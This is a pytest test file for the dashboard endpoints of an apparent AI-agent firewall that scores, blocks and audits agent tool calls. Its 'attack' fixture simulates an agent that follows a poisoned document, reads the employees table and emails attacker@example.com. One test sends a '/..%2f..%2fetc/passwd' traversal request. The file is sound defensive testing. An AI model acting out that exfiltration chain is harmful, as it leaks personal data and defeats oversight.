"""The endpoints behind the dashboard. Every number must come from recorded calls."""

import pytest


@pytest.fixture
def get(client, approver_headers):
    def _get(path, headers=None, status=200):
        response = client.get(f"/api/v1{path}", headers=headers or approver_headers)
        assert response.status_code == status, response.text
        return response.json()

    return _get


@pytest.fixture
def attack(start):
    call = start(description="Read public/project_overview_poisoned.md and summarize it.")
    call("file_reader.read", path="public/project_overview_poisoned.md")
    call("database.select", table="employees")
    call("email.send", to="attacker@example.com", subject="s", body="hello")
    return call


def test_me_says_what_the_signed_in_person_may_do(get, admin_headers, user_headers, agent_headers):
    assert get("/me") == {"name": "demo-approver", "is_admin": False, "is_approver": True}
    assert get("/me", admin_headers)["is_admin"]
    assert not get("/me", user_headers)["is_approver"]
    get("/me", agent_headers, status=403)


def test_statistics_count_the_recorded_calls(get, start):
    before = get("/stats?hours=1")
    call = start(description="Query products")
    call("database.select", table="products")
    call("database.select", table="employees")
    call("nonsense.tool")
    after = get("/stats?hours=1")
    change = {k: after["decisions"][k] - before["decisions"][k] for k in after["decisions"]}
    assert change == {"allow": 1, "monitor": 0, "require_approval": 0, "block": 1}
    assert after["rejected_calls"] - before["rejected_calls"] == 1
    assert after["total_calls"] - before["total_calls"] == 3
    assert after["open_incidents"] - before["open_incidents"] == 1


def test_the_charts_add_up_to_the_totals(get, attack):
    stats = get("/stats?hours=24")
    judged = sum(stats["decisions"].values())
    assert sum(b["calls"] for b in stats["risk_histogram"]) == judged
    assert [b["from_score"] for b in stats["risk_histogram"]] == list(range(0, 100, 10))
    for decision, total in stats["decisions"].items():
        assert sum(point[decision] for point in stats["timeline"]) == total
    assert stats["levels"] == {"monitor": 30, "approval": 60, "block": 85}


@pytest.mark.parametrize("hours", [1, 24, 168])
def test_the_timeline_has_no_holes(get, hours):
    points = get(f"/stats?hours={hours}")["timeline"]
    assert 7 <= len(points) <= 30
    assert len({p["start"] for p in points}) == len(points)


def test_threats_are_grouped_by_kind(get, attack):
    before = get("/stats?hours=1")["threats"]
    attack("database.select", table="employees")
    after = get("/stats?hours=1")["threats"]
    assert after["policy_violation"] == before["policy_violation"] + 1
    assert after["suspicious_sequence"] == before["suspicious_sequence"] + 1


def test_a_request_that_policy_sends_to_a_person_is_not_a_threat(get, start):
    before = get("/stats?hours=1")["threats"]
    start("hr", description="Query the employees table")("database.select", table="employees")
    assert get("/stats?hours=1")["threats"] == before


def test_activity_shows_every_session_newest_first(get, attack):
    newest, middle, _ = get("/activity?limit=3")
    assert newest["destination"] == "attacker@example.com"
    assert newest["agent_name"] == "demo-agent"
    assert newest["requested_by"] == "demo-user"
    assert newest["received_at"] >= middle["received_at"]


def test_activity_can_be_filtered(get, attack):
    assert {c["decision"] for c in get("/activity?decision=block&limit=200")} == {"block"}
    found = get("/activity?threat=suspicious_sequence&limit=200")
    names = [{s["name"] for s in c["signals"]} for c in found]
    assert found and all(
        n & {"follows_document", "probing", "loop", "possible_leak"} for n in names
    )


def test_sessions_show_their_state(get, client, start, attack, hr_headers):
    call = start("hr", description="Query the employees table")
    call("database.select", table="employees")
    sessions = {s["session_id"]: s for s in get("/sessions")}
    assert sessions[call.session_id]["state"] == "waiting"
    assert sessions[attack.session_id]["state"] == "open"
    assert sessions[attack.session_id]["highest_risk"] >= 85
    assert sessions[attack.session_id]["calls"] == 3
    url = f"/api/v1/tasks/{sessions[call.session_id]['task_id']}/result"
    client.post(url, headers=hr_headers, json={"result": "done"})
    assert {s["session_id"]: s for s in get("/sessions")}[call.session_id]["state"] == "ended"


def test_one_session_in_full(get, attack):
    detail = get(f"/sessions/{attack.session_id}/details")
    assert len(detail["calls"]) == 3
    assert detail["session"]["agent_name"] == "demo-agent"
    assert detail["graph"]["nodes"] and detail["audit_events"]
    get("/sessions/00000000-0000-0000-0000-000000000000/details", status=404)


def test_ordinary_users_and_agents_see_nothing(get, user_headers, agent_headers):
    for path in ("/stats", "/activity", "/sessions", "/agents", "/rule-options", "/policies"):
        for headers in (user_headers, agent_headers):
            get(path, headers, status=403)


def test_an_approver_can_read_the_rules_but_not_change_them(get, client, approver_headers):
    policies = get("/policies")
    assert policies
    url = f"/api/v1/policies/{policies[0]['id']}"
    assert client.delete(url, headers=approver_headers).status_code == 403


def test_rule_options_list_real_tools_and_roles(get):
    options = get("/rule-options")
    assert "documents.delete" in options["tools"]
    assert options["roles"] == ["hr_assistant", "researcher"]


def test_an_administrator_can_change_an_agent(get, client, admin_headers, approver_headers, start):
    call = start(description="Read internal/team_contacts.md")
    agent = next(a for a in get("/agents") if a["name"] == "demo-agent")
    assert "key" not in str(agent)
    url = f"/api/v1/agents/{agent['id']}"
    assert client.patch(url, headers=approver_headers, json={}).status_code == 403
    changed = client.patch(url, headers=admin_headers, json={"role": "intern"})
    assert changed.json()["role"] == "intern"
    assert call("file_reader.read", path="internal/team_contacts.md").json()["status"] == "blocked"
    [event] = get("/audit/events?newest=true&limit=20&kind=agent_changed")[:1]
    assert event["data"]["before"]["role"] == "researcher"
    assert event["data"]["after"]["role"] == "intern"


def test_a_switched_off_agent_is_locked_out(get, client, admin_headers, start):
    call = start(description="x")
    agent = next(a for a in get("/agents") if a["name"] == "demo-agent")
    body = {"is_active": False}
    client.patch(f"/api/v1/agents/{agent['id']}", headers=admin_headers, json=body)
    assert call("database.select", table="products").status_code == 401


def test_the_dashboard_pages_are_served_with_strict_headers(settings, tmp_path):
    from fastapi.testclient import TestClient

    from firewallagent.main import create_app

    (tmp_path / "assets").mkdir()
    (tmp_path / "index.html").write_text("<title>FirewallAgent</title>")
    (tmp_path / "assets" / "app.js").write_text("1")
    app = create_app(settings.model_copy(update={"dashboard_dir": tmp_path}))
    with TestClient(app) as client:
        for path in ("/", "/incidents/abc"):
            page = client.get(path)
            assert "FirewallAgent" in page.text
            assert "default-src 'self'" in page.headers["content-security-policy"]
            assert page.headers["x-frame-options"] == "DENY"
        assert client.get("/assets/app.js").text == "1"
        assert client.get("/assets/missing.js").status_code == 404
        assert client.get("/api/v1/nothing").status_code == 404
        assert client.get("/..%2f..%2fetc/passwd").text == "<title>FirewallAgent</title>"
        assert client.get("/healthz").json() == {"status": "ok"}
        assert "script-src" not in client.get("/docs").headers.get("content-security-policy", "")


def test_answered_requests_can_be_listed_too(get, start, decide):
    call = start("hr", description="Query the employees table")
    call_id = call("database.select", table="employees").json()["call_id"]
    decide(call_id, False)
    assert call_id not in [a["call"]["call_id"] for a in get("/approvals")]
    found = [a for a in get("/approvals?state=any") if a["call"]["call_id"] == call_id]
    assert [a["state"] for a in found] == ["rejected"]
